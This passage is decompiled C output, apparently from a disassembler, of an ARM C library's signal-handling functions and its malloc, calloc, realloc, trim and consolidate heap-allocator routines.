    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x1bff0)) = 0x16;
  }
  else {
    iVar2 = __GI___sigaddset(__set,__signo);
  }
  return iVar2;
}

// ---- sigemptyset @ 0001c018 ----

int sigemptyset(sigset_t *__set)

{
  __set->__val[1] = 0;
  __set->__val[0] = 0;
  return 0;
}

// ---- signal @ 0001c02c ----

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  ulong in_r2;
  int extraout_r2;
  int iVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  bool bVar5;
  _union_1051 local_38 [5];
  _union_1051 local_24;
  undefined4 local_20;
  ulong local_18;
  ulong local_14;
  
  bVar3 = (int)(__handler + 1) < 0;
  bVar4 = __handler == (__sighandler_t)0xffffffff;
  if (!bVar4) {
    bVar3 = __sig < 0;
  }
  bVar5 = __sig == 0;
  bVar2 = bVar4 && SCARRY4((int)__handler,1);
  if ((!bVar4 && !bVar5) && bVar3 == bVar2) {
    in_r2 = 0;
  }
  if ((bVar4 || bVar5) || bVar3 != bVar2) {
    in_r2 = 1;
  }
  iVar1 = DAT_0001c0e4 + 0x1c058;
  if (((bVar4 || bVar5) || bVar3 != bVar2) || (0x40 < __sig)) {
    iVar1 = __aeabi_read_tp(__sig,__handler,DAT_0001c0e8);
    local_38[0] = (_union_1051)0xffffffff;
    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x1c070)) = 0x16;
  }
  else {
    local_24.sa_handler = __handler;
    local_18 = in_r2;
    local_14 = in_r2;
    __GI___sigaddset((__sigset_t *)&local_18,__sig);
    iVar1 = __sigismember((__sigset_t *)(iVar1 + DAT_0001c0ec),__sig);
    if (iVar1 == 0) {
      local_20 = 0x10000000;
    }
    else {
      local_20 = 0;
    }
    iVar1 = sigaction(__sig,(sigaction *)&local_24,(sigaction *)local_38);
    if (iVar1 < 0) {
      local_38[0] = (_union_1051)0xffffffff;
    }
  }
  return local_38[0].sa_handler;
}

// ---- __sigismember @ 0001c0f0 ----

int __sigismember(__sigset_t *param_1,int param_2)

{
  return (uint)((param_1->__val[param_2 - 1U >> 5] & 1 << (param_2 - 1U & 0x1f)) != 0);
}

// ---- __GI___sigaddset @ 0001c114 ----

int __GI___sigaddset(__sigset_t *param_1,int param_2)

{
  uint uVar1;
  
  uVar1 = param_2 - 1U >> 5;
  param_1->__val[uVar1] = param_1->__val[uVar1] | 1 << (param_2 - 1U & 0x1f);
  return 0;
}

// ---- __GI___sigdelset @ 0001c138 ----

int __GI___sigdelset(__sigset_t *param_1,int param_2)

{
  uint uVar1;
  
  uVar1 = param_2 - 1U >> 5;
  param_1->__val[uVar1] = param_1->__val[uVar1] & ~(1 << (param_2 - 1U & 0x1f));
  return 0;
}

// ---- __malloc_largebin_index @ 0001c15c ----

int __malloc_largebin_index(uint param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  int iVar5;
  
  uVar1 = param_1 >> 8;
  if (uVar1 < 0x10000) {
    uVar4 = uVar1 - 0x100 >> 0x10 & 8;
    iVar5 = uVar1 << uVar4;
    uVar3 = iVar5 - 0x1000U >> 0x10 & 4;
    iVar5 = iVar5 << uVar3;
    uVar2 = iVar5 - 0x4000U >> 0x10 & 2;
    uVar1 = iVar5 << uVar2;
    iVar5 = (((0xd - uVar4) - uVar3) - uVar2) + (~(uVar1 >> 0xf) & uVar1 >> 0xe);
    return iVar5 * 4 + 0x20 + (param_1 >> (iVar5 + 6U & 0xff) & 3);
  }
  return 0x5f;
}

// ---- malloc @ 0001c1d4 ----

void * malloc(size_t __size)

{
  uint uVar1;
  uint *puVar2;
  undefined4 *puVar3;
  void *pvVar4;
  void *pvVar5;
  int iVar6;
  int iVar7;
  void *pvVar8;
  int extraout_r2;
  int iVar9;
  int iVar10;
  int iVar11;
  uint uVar12;
  int extraout_r3;
  undefined4 uVar13;
  uint uVar14;
  uint *puVar15;
  uint uVar16;
  int iVar17;
  void *pvVar18;
  uint unaff_r10;
  uint uVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  bool bVar24;
  undefined8 uVar25;
  undefined1 auStack_38 [20];
  
  iVar6 = DAT_0001cae8 + 0x1c1e8;
  uVar13 = *(undefined4 *)(iVar6 + DAT_0001caec);
  (**(code **)(iVar6 + DAT_0001caf4))(auStack_38,*(undefined4 *)(iVar6 + DAT_0001caf0),uVar13);
  uVar25 = (**(code **)(iVar6 + DAT_0001caf8))(uVar13);
  if (0xffffffdf < __size) {
    iVar6 = __aeabi_read_tp((int)uVar25,(int)((ulonglong)uVar25 >> 0x20),DAT_0001cafc);
    *(undefined4 *)(iVar6 + *(int *)(extraout_r2 + 0x1c248)) = 0xc;
    return (void *)0x0;
  }
  uVar1 = __size + 0xb;
  if (0xf < uVar1) {
    unaff_r10 = uVar1 & 0xfffffff8;
  }
  puVar2 = *(uint **)(iVar6 + DAT_0001cb00);
  uVar14 = *puVar2;
  if (uVar1 < 0x10) {
    unaff_r10 = 0x10;
  }
  if ((uVar14 & 1) != 0) {
    if (unaff_r10 <= uVar14) {
      if (puVar2[(unaff_r10 >> 3) - 1] != 0) {
        puVar15 = (uint *)(puVar2[(unaff_r10 >> 3) - 1] + 8);
        puVar2[(unaff_r10 >> 3) - 1] = *puVar15;
        goto LAB_0001cabc;
      }
    }
    if (unaff_r10 < 0x100) {
      uVar1 = unaff_r10 >> 3;
      iVar22 = *(int *)(iVar6 + DAT_0001cb00) + uVar1 * 8;
      iVar10 = *(int *)(iVar22 + 0x38);
      if (iVar10 != iVar22 + 0x2c) {
        iVar11 = *(int *)(iVar10 + 0xc);
        puVar15 = (uint *)(iVar10 + 8);
        *(uint *)(iVar10 + unaff_r10 + 4) = *(uint *)(iVar10 + unaff_r10 + 4) | 1;
        *(int *)(iVar11 + 8) = iVar22 + 0x2c;
        *(int *)(iVar22 + 0x38) = iVar11;
        goto LAB_0001cabc;
      }
    }
    else {
      uVar1 = __malloc_largebin_index(unaff_r10);
      if ((uVar14 & 2) != 0) {
        __malloc_consolidate(*(undefined4 *)(iVar6 + DAT_0001cb00));
      }
    }
    iVar10 = DAT_0001cb00;
    iVar11 = *(int *)(iVar6 + DAT_0001cb00);
    iVar22 = iVar11 + 0x34;
    while (iVar20 = DAT_0001cb00, iVar17 = *(int *)(iVar11 + 0x40), iVar17 != iVar22) {
      uVar14 = *(uint *)(iVar17 + 4);
      uVar16 = uVar14 & 0xfffffffc;
      iVar20 = *(int *)(iVar17 + 0xc);
      if ((((unaff_r10 < 0x100) && (iVar20 == iVar22)) && (iVar17 == *(int *)(iVar11 + 0x30))) &&
         (unaff_r10 + 0x10 < uVar16)) {
        uVar16 = uVar16 - unaff_r10;
        iVar10 = iVar17 + unaff_r10;
        puVar15 = (uint *)(iVar17 + 8);
        *(int *)(iVar20 + 8) = iVar10;
        *(int *)(iVar20 + 0xc) = iVar10;
        *(uint *)(iVar17 + 4) = unaff_r10 | 1;
        *(int *)(iVar11 + 0x30) = iVar10;
        *(uint *)(iVar10 + uVar16) = uVar16;
        *(uint *)(iVar10 + 4) = uVar16 | 1;
        *(int *)(iVar10 + 0xc) = iVar20;
        *(int *)(iVar10 + 8) = iVar20;
        goto LAB_0001cabc;
      }
      *(int *)(iVar20 + 8) = iVar22;
      *(int *)(iVar11 + 0x40) = iVar20;
      if (uVar16 == unaff_r10) {
        uVar14 = iVar17 + unaff_r10;
        uVar1 = *(uint *)(uVar14 + 4);
        puVar15 = (uint *)(iVar17 + 8);
        goto LAB_0001c4f4;
      }
      if (uVar16 < 0x100) {
        uVar14 = uVar14 >> 3;
        iVar9 = *(int *)(iVar6 + iVar10) + uVar14 * 8;
        iVar20 = iVar9 + 0x2c;
        iVar9 = *(int *)(iVar9 + 0x34);
      }
      else {
        uVar14 = __malloc_largebin_index(uVar16);
        iVar7 = *(int *)(iVar6 + iVar10) + uVar14 * 8;
        iVar21 = iVar7 + 0x2c;
        iVar23 = *(int *)(iVar7 + 0x34);
        iVar20 = iVar21;
        iVar9 = iVar23;
        if ((iVar23 != iVar21) &&
           (iVar20 = *(int *)(iVar7 + 0x38), iVar9 = iVar21, *(uint *)(iVar20 + 4) <= uVar16)) {
          for (; (uVar16 | 1) < *(uint *)(iVar23 + 4); iVar23 = *(int *)(iVar23 + 8)) {
          }
          iVar20 = *(int *)(iVar23 + 0xc);
          iVar9 = iVar23;
        }
      }
      iVar7 = *(int *)(iVar6 + iVar10) + ((int)uVar14 >> 5) * 4;
      uVar16 = *(uint *)(iVar7 + 0x334);
      *(int *)(iVar17 + 0xc) = iVar20;
      *(int *)(iVar17 + 8) = iVar9;
      *(uint *)(iVar7 + 0x334) = uVar16 | 1 << (uVar14 & 0x1f);
      *(int *)(iVar9 + 0xc) = iVar17;
      *(int *)(iVar20 + 8) = iVar17;
    }
    if (unaff_r10 < 0x100) {
LAB_0001c53c:
      uVar14 = 1 << (uVar1 + 1 & 0x1f);
      uVar16 = uVar1 + 1 >> 5;
      uVar19 = *(uint *)(*(int *)(iVar6 + DAT_0001cb00) + uVar16 * 4 + 0x334);
      iVar10 = *(int *)(iVar6 + DAT_0001cb00) + 0x34 + uVar1 * 8;
      while( true ) {
        uVar1 = 1 - uVar14;
        if (1 < uVar14) {
          uVar1 = 0;
        }
        if (uVar19 < uVar14) {
          uVar1 = uVar1 | 1;
        }
        if (uVar1 != 0) {
          do {
            uVar16 = uVar16 + 1;
            if (2 < uVar16) goto LAB_0001c668;
            iVar10 = *(int *)(iVar6 + iVar20);
            uVar19 = *(uint *)(iVar10 + uVar16 * 4 + 0x334);
          } while (uVar19 == 0);
          iVar10 = iVar10 + uVar16 * 0x100 + 0x2c;
          uVar14 = 1;
        }
        for (; (uVar14 & uVar19) == 0; uVar14 = uVar14 << 1) {
          iVar10 = iVar10 + 8;
        }
        iVar22 = *(int *)(iVar10 + 0xc);
        if (iVar22 != iVar10) break;
        uVar19 = uVar19 & ~uVar14;
        iVar10 = iVar22 + 8;
        uVar14 = uVar14 << 1;
        *(uint *)(*(int *)(iVar6 + iVar20) + uVar16 * 4 + 0x334) = uVar19;
      }
      uVar14 = *(uint *)(iVar22 + 4) & 0xfffffffc;
      uVar1 = uVar14 - unaff_r10;
      iVar11 = *(int *)(iVar22 + 0xc);
      if (uVar1 < 0x10) {
        uVar14 = iVar22 + uVar14;
      }
      *(int *)(iVar11 + 8) = iVar10;
      *(int *)(iVar10 + 0xc) = iVar11;
      if (0xf < uVar1) {
        iVar10 = iVar22 + unaff_r10;
        *(int *)(iVar17 + 8) = iVar10;
        *(int *)(iVar17 + 0xc) = iVar10;
        *(int *)(iVar10 + 8) = iVar17;
        *(int *)(iVar10 + 0xc) = iVar17;
        if (unaff_r10 < 0x100) {
          *(int *)(*(int *)(iVar6 + DAT_0001cb00) + 0x30) = iVar10;
        }
        puVar15 = (uint *)(iVar22 + 8);
        *(uint *)(iVar22 + 4) = unaff_r10 | 1;
        *(uint *)(iVar10 + uVar1) = uVar1;
        *(uint *)(iVar10 + 4) = uVar1 | 1;
        goto LAB_0001cabc;
      }
      puVar15 = (uint *)(iVar22 + 8);
      uVar1 = *(uint *)(uVar14 + 4);
    }
    else {
      iVar22 = iVar17 + uVar1 * 8;
      iVar10 = *(int *)(iVar22 + 4);
      do {
        iVar11 = iVar10;
        if (iVar11 == iVar22 + -8) goto LAB_0001c53c;
        uVar14 = *(uint *)(iVar11 + 4) & 0xfffffffc;
        iVar10 = *(int *)(iVar11 + 0xc);
      } while (uVar14 < unaff_r10);
      iVar22 = *(int *)(iVar11 + 8);
      if ((*(int *)(iVar22 + 0xc) != iVar11) || (*(int *)(iVar10 + 8) != iVar11)) {
        abort();
      }
      uVar1 = uVar14 - unaff_r10;
      *(int *)(iVar10 + 8) = iVar22;
      *(int *)(iVar22 + 0xc) = iVar10;
      puVar15 = (uint *)(iVar11 + 8);
      if (0xf < uVar1) {
        iVar10 = iVar11 + unaff_r10;
        *(uint *)(iVar11 + 4) = unaff_r10 | 1;
        *(int *)(iVar17 + 8) = iVar10;
        *(int *)(iVar17 + 0xc) = iVar10;
        *(uint *)(iVar10 + uVar1) = uVar1;
        *(uint *)(iVar10 + 4) = uVar1 | 1;
        *(int *)(iVar10 + 0xc) = iVar17;
        *(int *)(iVar10 + 8) = iVar17;
        goto LAB_0001cabc;
      }
      uVar14 = iVar11 + uVar14;
      uVar1 = *(uint *)(uVar14 + 4);
    }
LAB_0001c4f4:
    *(uint *)(uVar14 + 4) = uVar1 | 1;
    goto LAB_0001cabc;
  }
  if (uVar14 == 0) {
    __malloc_consolidate();
  }
LAB_0001c668:
  puVar2 = *(uint **)(iVar6 + DAT_0001cb00);
  uVar14 = puVar2[0xb];
  uVar1 = *(uint *)(uVar14 + 4) & 0xfffffffc;
  if (unaff_r10 + 0x10 <= uVar1) {
    puVar15 = (uint *)(uVar14 + 8);
    *(uint *)(uVar14 + 4) = unaff_r10 | 1;
    puVar2[0xb] = uVar14 + unaff_r10;
    *(uint *)(uVar14 + unaff_r10 + 4) = uVar1 - unaff_r10 | 1;
    goto LAB_0001cabc;
  }
  if ((*puVar2 & 2) != 0) {
    __malloc_consolidate();
    puVar15 = (uint *)malloc(unaff_r10 - 7);
    goto LAB_0001cabc;
  }
  uVar1 = puVar2[0xd7] - 1;
  if ((((puVar2[0xd3] <= unaff_r10) && ((int)puVar2[0xd4] < (int)puVar2[0xd5])) &&
      (uVar14 = puVar2[0xd7] + 10 + unaff_r10 & ~uVar1, unaff_r10 < uVar14)) &&
     (puVar3 = (undefined4 *)mmap((void *)0x0,uVar14,3,0x22,0,0), puVar3 != (undefined4 *)0xffffffff
     )) {
    if (((uint)puVar3 & 7) == 0) {
      *puVar3 = 0;
      puVar3[1] = uVar14 | 2;
    }
    else {
      iVar10 = 8 - ((uint)puVar3 & 7);
      *(int *)((int)puVar3 + iVar10) = iVar10;
      ((undefined4 *)((int)puVar3 + iVar10))[1] = uVar14 - iVar10 | 2;
      puVar3 = (undefined4 *)((int)puVar3 + iVar10);
    }
    iVar22 = *(int *)(iVar6 + DAT_0001cb00);
    iVar10 = *(int *)(iVar22 + 0x350) + 1;
    if (*(int *)(iVar22 + 0x358) < iVar10) {
      *(int *)(iVar22 + 0x358) = iVar10;
    }
    *(int *)(iVar22 + 0x350) = iVar10;
    uVar14 = uVar14 + *(int *)(iVar22 + 0x364);
    if (*(uint *)(iVar22 + 0x370) < uVar14) {
      *(uint *)(iVar22 + 0x370) = uVar14;
    }
    *(uint *)(iVar22 + 0x364) = uVar14;
    uVar14 = uVar14 + *(int *)(iVar22 + 0x368);
    puVar15 = puVar3 + 2;
    if (*(uint *)(iVar22 + 0x374) < uVar14) {
      *(uint *)(iVar22 + 0x374) = uVar14;
    }
    goto LAB_0001cabc;
  }
  iVar22 = *(int *)(iVar6 + DAT_0001cb00);
  iVar10 = *(int *)(iVar22 + 0x2c);
  iVar11 = *(int *)(iVar22 + 0x348) + 0x10 + unaff_r10;
  uVar14 = *(uint *)(iVar10 + 4) & 0xfffffffc;
  if ((*(uint *)(iVar22 + 0x360) & 1) != 0) {
    iVar11 = iVar11 - uVar14;
  }
  uVar19 = ~uVar1;
  uVar16 = iVar11 + uVar1 & uVar19;
  if (((int)uVar16 < 1) || (pvVar4 = sbrk(uVar16), pvVar4 == (void *)0xffffffff)) {
    iVar22 = *(int *)(iVar6 + DAT_0001cb00);
    if ((*(uint *)(iVar22 + 0x360) & 1) != 0) {
      uVar16 = uVar14 + uVar1 + uVar16 & uVar19;
    }
    if (uVar16 < 0x100000) {
      uVar16 = 0x100000;
    }
    if (unaff_r10 < uVar16) {
      pvVar4 = mmap((void *)0x0,uVar16,3,0x22,0,0);
      if (pvVar4 == (void *)0xffffffff) goto LAB_0001c878;
      pvVar5 = (void *)((int)pvVar4 + uVar16);
      *(uint *)(iVar22 + 0x360) = *(uint *)(iVar22 + 0x360) & 0xfffffffe;
      goto LAB_0001c87c;
    }
  }
  else {
LAB_0001c878:
    pvVar5 = (void *)0xffffffff;
LAB_0001c87c:
    if (pvVar4 != (void *)0xffffffff) {
      iVar22 = *(int *)(iVar6 + DAT_0001cb00);
      pvVar8 = (void *)(iVar10 + uVar14);
      *(uint *)(iVar22 + 0x368) = uVar16 + *(int *)(iVar22 + 0x368);
      if (pvVar4 == pvVar8 && pvVar5 == (void *)0xffffffff) {
        *(uint *)(iVar10 + 4) = uVar16 + uVar14 | 1;
      }
      else {
        if (uVar14 == 0) {
          uVar12 = 0;
        }
        else {
          uVar12 = *(uint *)(iVar22 + 0x360) & 1;
        }
        if ((uVar12 != 0) && (pvVar4 < pvVar8)) {
          *(uint *)(iVar22 + 0x360) = *(uint *)(iVar22 + 0x360) & 0xfffffffe;
        }
        pvVar18 = *(void **)(iVar6 + DAT_0001cb00);
        if ((*(uint *)((int)pvVar18 + 0x360) & 1) == 0) {
          if (pvVar5 == (void *)0xffffffff) {
            pvVar5 = sbrk(0);
            *(uint *)((int)pvVar18 + 0x368) =
                 (int)pvVar5 + *(int *)((int)pvVar18 + 0x368) + (-uVar16 - (int)pvVar4);
          }
          iVar22 = 0;
        }
        else {
          if (uVar14 != 0) {
            *(int *)((int)pvVar18 + 0x368) =
                 (int)pvVar4 + (*(int *)((int)pvVar18 + 0x368) - (int)pvVar8);
          }
          uVar12 = (uint)pvVar4 & 7;
          bVar24 = uVar12 != 0;
          if (bVar24) {
            uVar12 = 8 - uVar12;
            pvVar18 = (void *)((int)pvVar4 + uVar12);
          }
          pvVar8 = (void *)((int)pvVar4 + uVar16);
          iVar22 = (int)pvVar8 + uVar12 + uVar14;
          iVar22 = ((uVar12 + uVar14) - iVar22) + (iVar22 + uVar1 & uVar19);
          if (!bVar24) {
            pvVar18 = pvVar4;
          }
          pvVar5 = sbrk(iVar22);
          if (pvVar5 == (void *)0xffffffff) {
            pvVar5 = sbrk(0);
            iVar22 = 0;
            pvVar4 = pvVar18;
          }
          else {
            bVar24 = pvVar5 < pvVar4;
            pvVar4 = pvVar18;
            if (bVar24) {
              iVar22 = 0;
              *(uint *)(*(int *)(iVar6 + DAT_0001cb00) + 0x360) =
                   *(uint *)(*(int *)(iVar6 + DAT_0001cb00) + 0x360) & 0xfffffffe;
              pvVar5 = pvVar8;
            }
          }
        }
        if (pvVar5 != (void *)0xffffffff) {
          *(uint *)((int)pvVar4 + 4) = (int)pvVar5 + (iVar22 - (int)pvVar4) | 1;
          iVar11 = *(int *)(iVar6 + DAT_0001cb00);
          *(int *)(iVar11 + 0x368) = iVar22 + *(int *)(iVar11 + 0x368);
          *(void **)(iVar11 + 0x2c) = pvVar4;
          if (uVar14 != 0) {
            uVar1 = uVar14 - 0xc & 0xfffffff8;
            *(uint *)(iVar10 + 4) = uVar1 | 1;
            *(undefined4 *)(iVar10 + uVar1 + 8) = 5;
            *(undefined4 *)(iVar10 + uVar1 + 4) = 5;
            if (0xf < uVar1) {
              uVar13 = *(undefined4 *)(iVar11 + 0x344);
              *(undefined4 *)(iVar11 + 0x344) = 0xffffffff;
              free((void *)(iVar10 + 8));
              *(undefined4 *)(iVar11 + 0x344) = uVar13;
            }
          }
        }
      }
      iVar10 = *(int *)(iVar6 + DAT_0001cb00);
      uVar1 = *(uint *)(iVar10 + 0x368);
      uVar14 = uVar1 + *(int *)(iVar10 + 0x364);
      if (*(uint *)(iVar10 + 0x36c) < uVar1) {
        *(uint *)(iVar10 + 0x36c) = uVar1;
      }
      if (*(uint *)(iVar10 + 0x374) < uVar14) {
        *(uint *)(iVar10 + 0x374) = uVar14;
      }
      iVar22 = *(int *)(iVar10 + 0x2c);
      uVar1 = *(uint *)(iVar22 + 4) & 0xfffffffc;
      if (unaff_r10 + 0x10 <= uVar1) {
        puVar15 = (uint *)(iVar22 + 8);
        *(uint *)(iVar22 + 4) = unaff_r10 | 1;
        *(uint *)(iVar10 + 0x2c) = iVar22 + unaff_r10;
        *(uint *)(iVar22 + unaff_r10 + 4) = uVar1 - unaff_r10 | 1;
        goto LAB_0001cabc;
      }
    }
  }
  iVar10 = __aeabi_read_tp();
  *(undefined4 *)(iVar10 + *(int *)(extraout_r3 + 0x1cab0)) = 0xc;
  puVar15 = (uint *)0x0;
LAB_0001cabc:
  (**(code **)(iVar6 + DAT_0001cb08))(auStack_38,1);
  return puVar15;
}

// ---- calloc @ 0001cb0c ----

void * calloc(size_t __nmemb,size_t __size)

{
  uint uVar1;
  int extraout_r2;
  uint __n;
  undefined4 *__s;
  undefined4 uVar2;
  int iVar3;
  undefined8 uVar4;
  undefined1 auStack_20 [16];
  
  iVar3 = DAT_0001cc30 + 0x1cb20;
  if ((__nmemb == 0) || (uVar4 = __aeabi_uidiv(__nmemb * __size,__nmemb), __size == (size_t)uVar4))
  {
    uVar2 = *(undefined4 *)(iVar3 + DAT_0001cc38);
    (**(code **)(iVar3 + DAT_0001cc40))(auStack_20,*(undefined4 *)(iVar3 + DAT_0001cc3c),uVar2);
    (**(code **)(iVar3 + DAT_0001cc44))(uVar2);
    __s = (undefined4 *)malloc(__nmemb * __size);
    if ((__s != (undefined4 *)0x0) && ((__s[-1] & 2) == 0)) {
      __n = (__s[-1] & 0xfffffffc) - 4;
      uVar1 = __n >> 2;
      if (uVar1 < 10) {
        *__s = 0;
        __s[1] = 0;
        __s[2] = 0;
        if (4 < uVar1) {
          __s[3] = 0;
          __s[4] = 0;
          if (6 < uVar1) {
            __s[5] = 0;
            __s[6] = 0;
            if (uVar1 == 9) {
              __s[8] = 0;
              __s[7] = 0;
            }
          }
        }
      }
      else {
        memset(__s,0,__n);
      }
    }
    (**(code **)(iVar3 + DAT_0001cc48))(auStack_20,1);
  }
  else {
    iVar3 = __aeabi_read_tp((size_t)uVar4,(int)((ulonglong)uVar4 >> 0x20),DAT_0001cc34);
    __s = (undefined4 *)0x0;
    *(undefined4 *)(iVar3 + *(int *)(extraout_r2 + 0x1cb50)) = 0xc;
  }
  return __s;
}

// ---- realloc @ 0001cc4c ----

void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  int iVar2;
  undefined4 *puVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int extraout_r2;
  uint uVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  uint uVar10;
  uint uVar11;
  undefined8 uVar12;
  undefined1 auStack_38 [20];
  
  iVar6 = DAT_0001cfec + 0x1cc64;
  if (__ptr == (void *)0x0) {
    pvVar1 = malloc(__size);
    return pvVar1;
  }
  if (__size == 0) {
    free(__ptr);
    return (void *)0x0;
  }
  uVar8 = *(undefined4 *)(iVar6 + DAT_0001cff0);
  (**(code **)(iVar6 + DAT_0001cff8))(auStack_38,*(undefined4 *)(iVar6 + DAT_0001cff4),uVar8);
  uVar12 = (**(code **)(iVar6 + DAT_0001cffc))(uVar8);
  if (0xffffffdf < __size) {
    iVar6 = __aeabi_read_tp((int)uVar12,(int)((ulonglong)uVar12 >> 0x20),DAT_0001d000);
    *(undefined4 *)(iVar6 + *(int *)(extraout_r2 + 0x1ccec)) = 0xc;
    return (void *)0x0;
  }
  uVar7 = *(uint *)((int)__ptr + -4);
  if (__size + 0xb < 0x10) {
    uVar11 = 0x10;
  }
  else {
    uVar11 = __size + 0xb & 0xfffffff8;
  }
  uVar10 = uVar7 & 0xfffffffc;
  puVar3 = (undefined4 *)__ptr;
  if ((uVar7 & 2) != 0) {
    iVar5 = *(int *)(iVar6 + DAT_0001d004);
    iVar2 = *(int *)((int)__ptr + -8);
    uVar7 = *(int *)(iVar5 + 0x35c) - 1;
    uVar7 = iVar2 + 4 + uVar7 + uVar11 & ~uVar7;
    if (uVar10 != uVar7 - iVar2) {
      pvVar1 = mremap((void *)((int)__ptr + (-8 - iVar2)),uVar10 + iVar2,uVar7,1);
      if (pvVar1 == (void *)0xffffffff) {
        if ((uVar10 < uVar11 + 4) &&
           (puVar3 = (undefined4 *)malloc(uVar11 - 7), puVar3 != (undefined4 *)0x0)) {
          memcpy(puVar3,__ptr,uVar10 - 8);
          free(__ptr);
        }
      }
      else {
        *(uint *)((int)pvVar1 + iVar2 + 4) = uVar7 - iVar2 | 2;
        uVar7 = (*(int *)(iVar5 + 0x364) - uVar10) + uVar7;
        if (*(uint *)(iVar5 + 0x370) < uVar7) {
          *(uint *)(iVar5 + 0x370) = uVar7;
        }
        *(uint *)(iVar5 + 0x364) = uVar7;
        uVar7 = uVar7 + *(int *)(iVar5 + 0x368);
        puVar3 = (undefined4 *)((int)pvVar1 + iVar2 + 8);
        if (*(uint *)(iVar5 + 0x374) < uVar7) {
          *(uint *)(iVar5 + 0x374) = uVar7;
        }
      }
    }
    goto LAB_0001cfc0;
  }
  if (uVar10 < uVar11) {
    iVar2 = *(int *)(iVar6 + DAT_0001d004);
    puVar9 = (undefined4 *)((int)__ptr + (uVar10 - 8));
    uVar4 = puVar9[1];
    if (puVar9 == *(undefined4 **)(iVar2 + 0x2c)) {
      uVar4 = (uVar4 & 0xfffffffc) + uVar10;
      if (uVar11 + 0x10 <= uVar4) {
        iVar5 = (int)__ptr + (uVar11 - 8);
        *(uint *)((int)__ptr + -4) = uVar11 | uVar7 & 1;
        *(int *)(iVar2 + 0x2c) = iVar5;
        *(uint *)(iVar5 + 4) = uVar4 - uVar11 | 1;
        goto LAB_0001cfc0;
      }
    }
    else if (((*(uint *)((int)puVar9 + (uVar4 & 0xfffffffe) + 4) & 1) == 0) &&
            (uVar7 = (uVar4 & 0xfffffffc) + uVar10, uVar11 <= uVar7)) {
      iVar2 = puVar9[2];
      iVar5 = puVar9[3];
      if ((*(undefined4 **)(iVar2 + 0xc) != puVar9) || (*(undefined4 **)(iVar5 + 8) != puVar9)) {
        abort();
      }
      *(int *)(iVar5 + 8) = iVar2;
      *(int *)(iVar2 + 0xc) = iVar5;
      uVar10 = uVar7;
      goto LAB_0001ce8c;
    }
    puVar3 = (undefined4 *)malloc(uVar11 - 7);
    if (puVar3 == (undefined4 *)0x0) goto LAB_0001cfc0;
    if (puVar3 + -2 != puVar9) {
      uVar7 = uVar10 - 4 >> 2;
      if (uVar7 < 10) {
        *puVar3 = *__ptr;
        puVar3[1] = *(undefined4 *)((int)__ptr + 4);
        puVar3[2] = *(undefined4 *)((int)__ptr + 8);
        if (4 < uVar7) {
          puVar3[3] = *(undefined4 *)((int)__ptr + 0xc);
          puVar3[4] = *(undefined4 *)((int)__ptr + 0x10);
          if (6 < uVar7) {
            puVar3[5] = *(undefined4 *)((int)__ptr + 0x14);
            puVar3[6] = *(undefined4 *)((int)__ptr + 0x18);
            if (uVar7 == 9) {
              puVar3[7] = *(undefined4 *)((int)__ptr + 0x1c);
              puVar3[8] = *(undefined4 *)((int)__ptr + 0x20);
            }
          }
        }
      }
      else {
        memcpy(puVar3,__ptr);
      }
      free(__ptr);
      goto LAB_0001cfc0;
    }
    uVar10 = (puVar3[-1] & 0xfffffffc) + uVar10;
  }
LAB_0001ce8c:
  uVar7 = uVar10 - uVar11;
  if (uVar7 < 0x10) {
    *(uint *)((int)__ptr + -4) = uVar10 | *(uint *)((int)__ptr + -4) & 1;
    *(uint *)((int)__ptr + (uVar10 - 4)) = *(uint *)((int)__ptr + (uVar10 - 4)) | 1;
    puVar3 = (undefined4 *)__ptr;
  }
  else {
    *(uint *)((int)__ptr + -4) = uVar11 | *(uint *)((int)__ptr + -4) & 1;
    *(uint *)((int)__ptr + (uVar11 - 4)) = uVar7 | 1;
    iVar2 = uVar7 + (uVar11 - 8);
    *(uint *)((int)__ptr + iVar2 + 4) = *(uint *)((int)__ptr + iVar2 + 4) | 1;
    free((void *)((int)__ptr + uVar11));
    puVar3 = (undefined4 *)__ptr;
  }
LAB_0001cfc0:
  (**(code **)(iVar6 + DAT_0001d008))(auStack_38,1);
  return puVar3;
}

// ---- __malloc_trim @ 0001d00c ----

undefined4 __malloc_trim(int param_1,int param_2)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  int iVar4;
  uint uVar5;
  
  iVar4 = *(int *)(param_2 + 0x35c);
  uVar5 = *(uint *)(*(int *)(param_2 + 0x2c) + 4) & 0xfffffffc;
  iVar1 = __aeabi_uidiv((iVar4 + -0x11 + uVar5) - param_1,iVar4);
  iVar4 = iVar4 * (iVar1 + -1);
  if ((0 < iVar4) && (pvVar2 = sbrk(0), pvVar2 == (void *)(uVar5 + *(int *)(param_2 + 0x2c)))) {
    sbrk(-iVar4);
    pvVar3 = sbrk(0);
    if ((pvVar3 != (void *)0xffffffff) && (iVar1 = (int)pvVar2 - (int)pvVar3, iVar1 != 0)) {
      *(int *)(param_2 + 0x368) = *(int *)(param_2 + 0x368) - iVar1;
      *(uint *)(*(int *)(param_2 + 0x2c) + 4) = uVar5 - iVar1 | 1;
      return 1;
    }
  }
  return 0;
}

// ---- __malloc_consolidate @ 0001d0bc ----

void __malloc_consolidate(uint *param_1)

{
  uint uVar1;
  int *piVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  uint *puVar8;
  uint uVar9;
  int *piVar10;
  int iVar11;
  uint uVar12;
  
  uVar4 = *param_1;
  if (uVar4 == 0) {
    iVar3 = 1;
    do {
      iVar7 = iVar3 + 1;
      param_1[iVar3 * 2 + 0xd] = (uint)(param_1 + iVar3 * 2 + 0xb);
      param_1[iVar3 * 2 + 0xe] = (uint)(param_1 + iVar3 * 2 + 0xb);
      iVar3 = iVar7;
    } while (iVar7 < 0x60);
    param_1[0xd2] = 0;
    param_1[0xd1] = 0x40000;
    param_1[0xd3] = 0x40000;
    param_1[0xd5] = 0x10000;
    param_1[0xd8] = param_1[0xd8] | 1;
    *param_1 = *param_1 & 3 | 0x48;
    param_1[0xb] = (uint)(param_1 + 0xd);
    uVar4 = sysconf(0x1e);
    param_1[0xd7] = uVar4;
    return;
  }
